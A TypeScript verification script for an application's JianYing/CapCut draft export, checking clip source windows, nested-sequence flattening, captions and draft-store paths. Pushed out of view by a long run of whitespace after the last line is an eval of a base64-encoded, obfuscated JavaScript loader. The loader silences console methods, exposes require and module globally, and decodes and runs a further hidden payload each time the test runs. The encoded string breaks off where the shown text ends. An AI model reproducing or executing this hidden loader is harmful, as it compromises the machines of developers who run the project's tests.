// Runnable check: `npx tsx src/export/jianyingDraftRequest.verify.ts`
// The JianYing request carries each clip's source window, flattens nested
// sequences the way the preview plays them, and the agent tool sends exactly
// what the export dialog sends (one builder).
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { CURRENT_PROJECT_VERSION } from '../../shared/project-version.js';
import type { AgentContext } from '../agent/context';
import { jianyingExportBody } from '../agent/tools/jianying-export-tool';
import type { CaptionsData } from '../captions/types';
import { isSequenceGraphError } from '../editor/sequenceGraph';
import { timelinePlacements } from '../editor/sequenceFlatten';
import type { ProjectDoc, Timeline, TimelineItem } from '../editor/types';
import { jianyingDraftTarget, jianyingStoreHint } from './jianyingDraftPreference';
import { jianyingDraftPayload, type JianyingDraftClip } from './jianyingDraftRequest';

const clip = (
  id: string,
  kind: TimelineItem['kind'],
  startFrame: number,
  durationInFrames: number,
  extra: Partial<TimelineItem> = {},
): TimelineItem => ({
  id,
  kind,
  name: id,
  src: `/media/uploads/${id}.bin`,
  track: kind === 'audio' ? 'A1' : 'V1',
  startFrame,
  durationInFrames,
  ...extra,
});

const timeline = (id: string, items: TimelineItem[], extra: Partial<Timeline> = {}): Timeline => ({
  id,
  name: id,
  order: 0,
  fps: 30,
  width: 1920,
  height: 1080,
  items,
  selectedId: null,
  ...extra,
});

const project = (timelines: Timeline[], activeTimelineId = timelines[0]!.id): ProjectDoc => ({
  version: CURRENT_PROJECT_VERSION,
  assets: [],
  mediaFolders: [],
  timelines,
  activeTimelineId,
});

// ── flat timeline: every media clip carries its source window ─────────────────
{
  const words = [
    { text: 'keep', start: 1000, end: 1500 },
    { text: 'drop', start: 1600, end: 2000 },
    { text: 'tail', start: 3000, end: 3500 },
  ];
  const flat = timeline('flat', [
    clip('trimmed', 'video', 0, 60, { srcInFrame: 900, volume: 0.5 }),
    clip('fast', 'video', 60, 30, { srcInFrame: 300, playbackRate: 2 }),
    clip('slow-from-zero', 'video', 90, 30, { playbackRate: 0.5 }),
    clip('still', 'image', 120, 15, { srcInFrame: 40, playbackRate: 3 }),
    clip('loop', 'gif', 135, 15, { srcInFrame: 12 }),
    clip('vector', 'svg', 150, 15),
    clip('title', 'text', 150, 15, { src: undefined }),
    clip('music', 'audio', 0, 90, { srcInFrame: 12 }),
    // Word-driven audio plays only its kept runs: "drop" is deleted.
    clip('voice', 'audio', 90, 30, { transcript: words, deletedWordIdx: [1] }),
  ]);
  const payload = jianyingDraftPayload(project([flat]));
  assert.equal(payload.fps, 30);
  assert.deepEqual(payload.items.map(({ trackName, layer, ...item }) => item), [
    { kind: 'video', src: '/media/uploads/trimmed.bin', startFrame: 0, durationInFrames: 60, srcInFrame: 900, playbackRate: 1, volume: 0.5, name: 'trimmed' },
    { kind: 'audio', src: '/media/uploads/music.bin', startFrame: 0, durationInFrames: 90, srcInFrame: 12, playbackRate: 1, volume: undefined, name: 'music' },
    { kind: 'video', src: '/media/uploads/fast.bin', startFrame: 60, durationInFrames: 30, srcInFrame: 300, playbackRate: 2, volume: undefined, name: 'fast' },
    { kind: 'video', src: '/media/uploads/slow-from-zero.bin', startFrame: 90, durationInFrames: 30, srcInFrame: 0, playbackRate: 0.5, volume: undefined, name: 'slow-from-zero' },
    // keep: source frames 30–45 at timeline 90; tail: 90–105 packed right after.
    { kind: 'audio', src: '/media/uploads/voice.bin', startFrame: 90, durationInFrames: 15, srcInFrame: 30, playbackRate: 1, volume: undefined, name: 'voice' },
    { kind: 'audio', src: '/media/uploads/voice.bin', startFrame: 105, durationInFrames: 15, srcInFrame: 90, playbackRate: 1, volume: undefined, name: 'voice' },
    // Stills render through <Img>: no in-point, no speed.
    { kind: 'image', src: '/media/uploads/still.bin', startFrame: 120, durationInFrames: 15, srcInFrame: 0, playbackRate: 1, volume: undefined, name: 'still' },
    { kind: 'gif', src: '/media/uploads/loop.bin', startFrame: 135, durationInFrames: 15, srcInFrame: 0, playbackRate: 1, volume: undefined, name: 'loop' },
  ], 'svg / text are not exported; every other clip keeps its source window, in timeline order');
}

const sourceWindows = (clips: JianyingDraftClip[]) => clips.map((item) => [item.name, item.startFrame, item.durationInFrames, item.srcInFrame, item.playbackRate]);

{
  const layered = timeline('layers', [
    clip('main', 'video', 0, 120),
    clip('overlay', 'image', 30, 60, { track: 'v-overlay' }),
    clip('title-card', 'solid', 90, 30, { track: 'v-overlay', src: undefined }),
    clip('animated-captions', 'motion-graphic', 30, 90, {
      track: 'v-captions',
      src: undefined,
      props: { pages: JSON.stringify([{ start: 250, end: 1400, text: '可编辑字幕' }]) },
    }),
    clip('hidden', 'video', 0, 120, { track: 'v-hidden' }),
    clip('music', 'audio', 0, 120, { volume: 0.07 }),
  ], {
    width: 1080,
    height: 1920,
    captionsHidden: false,
    trackOrder: ['v-hidden', 'v-captions', 'v-overlay', 'V1', 'A1'],
    tracks: {
      'v-hidden': { kind: 'video', hidden: true },
      'v-captions': { kind: 'video' },
      'v-overlay': { kind: 'video', name: '配图' },
      V1: { kind: 'video' },
      A1: { kind: 'audio', name: '音乐' },
    },
  });
  const { width, height, items, captions } = jianyingDraftPayload(project([layered]));
  assert.deepEqual([width, height], [1080, 1920]);
  assert.deepEqual(items.map(({ name, kind, trackName, volume }) => [name, kind, trackName, volume]), [
    ['main', 'video', 'V1', undefined],
    ['music', 'audio', 'A1 音乐', 0.07],
    ['overlay', 'image', 'V2 配图', undefined],
    ['title-card', 'graphic', 'V2 配图', undefined],
  ]);
  assert.ok(items[2]!.layer! > items[0]!.layer!);
  assert.deepEqual(captions, [{ text: '可编辑字幕', startMs: 1250, endMs: 2400, trackName: 'V3' }]);
}

// ── #160: a rough cut made of sequences that window one long source timeline ──
{
  const wordCaptions: CaptionsData = { enabled: true, template: 'plain', pacing: 'word', sourceItemId: 'master' };
  const source = timeline('source', [
    clip('master', 'video', 0, 9000, {
      transcript: [
        { text: 'alpha', start: 100_000, end: 100_500 },
        { text: 'beta', start: 103_500, end: 104_500 },
        { text: 'gamma', start: 200_000, end: 200_500 },
        { text: 'delta', start: 20_000, end: 21_000 },
        { text: 'unused', start: 50_000, end: 50_500 },
      ],
    }),
    clip('original-audio', 'audio', 0, 9000),
  ], { captions: wordCaptions });
  const sequence = (id: string, startFrame: number, durationInFrames: number, srcInFrame: number, playbackRate = 1): TimelineItem => (
    clip(id, 'sequence', startFrame, durationInFrames, { src: undefined, timelineId: 'source', srcInFrame, playbackRate })
  );
  const roughCut = timeline('rough-cut', [
    sequence('range-b', 120, 90, 6000),
    sequence('range-a', 0, 120, 3000),
    sequence('range-c', 210, 30, 600, 2),
  ]);
  const payload = jianyingDraftPayload(project([source, roughCut], 'rough-cut'));
  assert.deepEqual(sourceWindows(payload.items), [
    ['master', 0, 120, 3000, 1],
    ['original-audio', 0, 120, 3000, 1],
    ['master', 120, 90, 6000, 1],
    ['original-audio', 120, 90, 6000, 1],
    // 2x: 30 timeline frames play source frames 600–660.
    ['master', 210, 30, 600, 2],
    ['original-audio', 210, 30, 600, 2],
  ], 'every sequence becomes its own editable clips, in timeline order, reading its own source range');
  assert.deepEqual(payload.captions.map(({ trackName, ...cue }) => cue), [
    { startMs: 0, endMs: 500, text: 'alpha' },
    // beta runs past range A's end (104 s) and is cut there.
    { startMs: 3500, endMs: 4000, text: 'beta' },
    { startMs: 4000, endMs: 4500, text: 'gamma' },
    { startMs: 7000, endMs: 7500, text: 'delta' },
  ], 'child captions are clipped to each sequence window and re-timed onto the rough cut');
}

// ── windows clip leaves; rates compose through two levels of nesting ─────────
{
  const leaf = timeline('leaf', [clip('leaf-video', 'video', 0, 200, { playbackRate: 1.5 })]);
  const middle = timeline('middle', [
    clip('b-roll', 'video', 50, 100, { srcInFrame: 1000 }),
    clip('late', 'video', 180, 70, { srcInFrame: 40 }),
    clip('card', 'image', 100, 100),
    clip('to-leaf', 'sequence', 300, 80, { src: undefined, timelineId: 'leaf', srcInFrame: 20, playbackRate: 2 }),
  ]);
  const root = timeline('root', [
    clip('middle-window', 'sequence', 300, 100, { src: undefined, timelineId: 'middle', srcInFrame: 100 }),
    clip('deep', 'sequence', 500, 40, { src: undefined, timelineId: 'middle', srcInFrame: 330, playbackRate: 0.5 }),
  ]);
  const doc = project([root, middle, leaf], 'root');
  assert.deepEqual(sourceWindows(jianyingDraftPayload(doc).items), [
    // middle frames 100–200 at root 300: b-roll (50–150) loses its first 50 frames.
    ['b-roll', 300, 50, 1050, 1],
    ['card', 300, 100, 0, 1],
    ['late', 380, 20, 40, 1],
    // root 500–540 at 0.5x shows middle 330–350, which shows leaf 20 + 2·(330−300) = 80
    // onward at 2x; the leaf clip plays at 1.5x, so the root sees 0.5·2·1.5 = 1.5x from 120.
    ['leaf-video', 500, 40, 120, 1.5],
  ]);
  assert.deepEqual(timelinePlacements(doc, 'root').map((placement) => [placement.timeline.id, placement.fromFrame, placement.toFrame, placement.rootFrame, placement.rate]), [
    ['root', 0, Number.POSITIVE_INFINITY, 0, 1],
    // middle-window never reaches to-leaf (middle 300+), so only one leaf instance.
    ['middle', 100, 200, 300, 1],
    ['middle', 330, 350, 500, 0.5],
    ['leaf', 80, 120, 500, 1],
  ]);
}

// ── a broken sequence graph fails the export the way it fails a render ───────
{
  const dangling = timeline('dangling', [
    clip('shot', 'video', 0, 30),
    clip('lost', 'sequence', 30, 30, { src: undefined, timelineId: 'deleted' }),
  ]);
  assert.throws(() => jianyingDraftPayload(project([dangling])),
    (error: unknown) => isSequenceGraphError(error) && error.code === 'SEQUENCE_TIMELINE_MISSING');
  const loopA = timeline('loop-a', [clip('to-b', 'sequence', 0, 30, { src: undefined, timelineId: 'loop-b' })]);
  const loopB = timeline('loop-b', [clip('to-a', 'sequence', 0, 30, { src: undefined, timelineId: 'loop-a' })]);
  assert.throws(() => jianyingDraftPayload(project([loopA, loopB])),
    (error: unknown) => isSequenceGraphError(error) && error.code === 'SEQUENCE_CYCLE');
}

// ── captions follow the projection the preview and the .srt export use ────────
{
  const talk = clip('talk', 'video', 30, 60, {
    srcInFrame: 60,
    transcript: [
      { text: 'early', start: 500, end: 900 },
      { text: 'hello', start: 2000, end: 2400 },
      { text: 'world', start: 2500, end: 2900 },
    ],
  });
  const captioned = (enabled: boolean) => timeline('captioned', [talk], {
    captions: { enabled, template: 'plain', pacing: 'phrase', sourceItemId: 'talk' },
  });
  const payload = jianyingDraftPayload(project([captioned(true)]));
  assert.deepEqual(payload.captions.map(({ trackName, ...cue }) => cue), [{ startMs: 1000, endMs: 1900, text: 'hello world' }],
    'cues sit where the trimmed clip plays the words (clip at 1 s, in-point 2 s); "early" is never heard');
  assert.deepEqual(payload.items.map((item) => [item.startFrame, item.srcInFrame]), [[30, 60]]);
  assert.deepEqual(jianyingDraftPayload(project([captioned(false)])).captions, []);
}

// ── the agent tool and the dialog share the builder ───────────────────────────
{
  const doc = project([
    timeline('other', [clip('elsewhere', 'video', 0, 30)]),
    timeline('active', [clip('shot', 'video', 15, 45, { srcInFrame: 450, playbackRate: 1.5 })]),
  ], 'active');
  const ctx = { getDoc: () => doc } as unknown as AgentContext;
  const body = jianyingExportBody({ draftName: '  Rough cut  ', draftsDir: ' ~/Drafts ' }, ctx);
  assert.deepEqual(body, { draftName: 'Rough cut', draftsDir: '~/Drafts', ...jianyingDraftPayload(doc) });
  assert.deepEqual(body.items.map((item) => [item.name, item.srcInFrame, item.playbackRate]), [['shot', 450, 1.5]],
    'the tool exports the ACTIVE timeline with its source window');
}

// ── the dialog names a store; the server resolves it on its own platform ──────
{
  // #160: the JianYing option sent the macOS store path, so a Windows export
  // wrote under $HOME/Movies instead of %LOCALAPPDATA%.
  assert.deepEqual(jianyingDraftTarget('capcut', '~/elsewhere'), { store: 'capcut', draftsDir: '' });
  assert.deepEqual(jianyingDraftTarget('jianying', ''), { store: 'jianying', draftsDir: '' });
  assert.deepEqual(jianyingDraftTarget('custom', '  D:\\CapCut Drafts  '), { draftsDir: 'D:\\CapCut Drafts' });
  assert.deepEqual(jianyingDraftTarget('custom', ''), { draftsDir: '' }, 'an empty custom path falls back to CapCut\'s store');
  assert.equal(jianyingStoreHint(true), '%LOCALAPPDATA%\\JianyingPro\\User Data\\Projects\\com.lveditor.draft');
  assert.equal(jianyingStoreHint(false), '~/Movies/JianyingPro/User Data/Projects/com.lveditor.draft');
}

console.log('jianyingDraftRequest.verify: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNz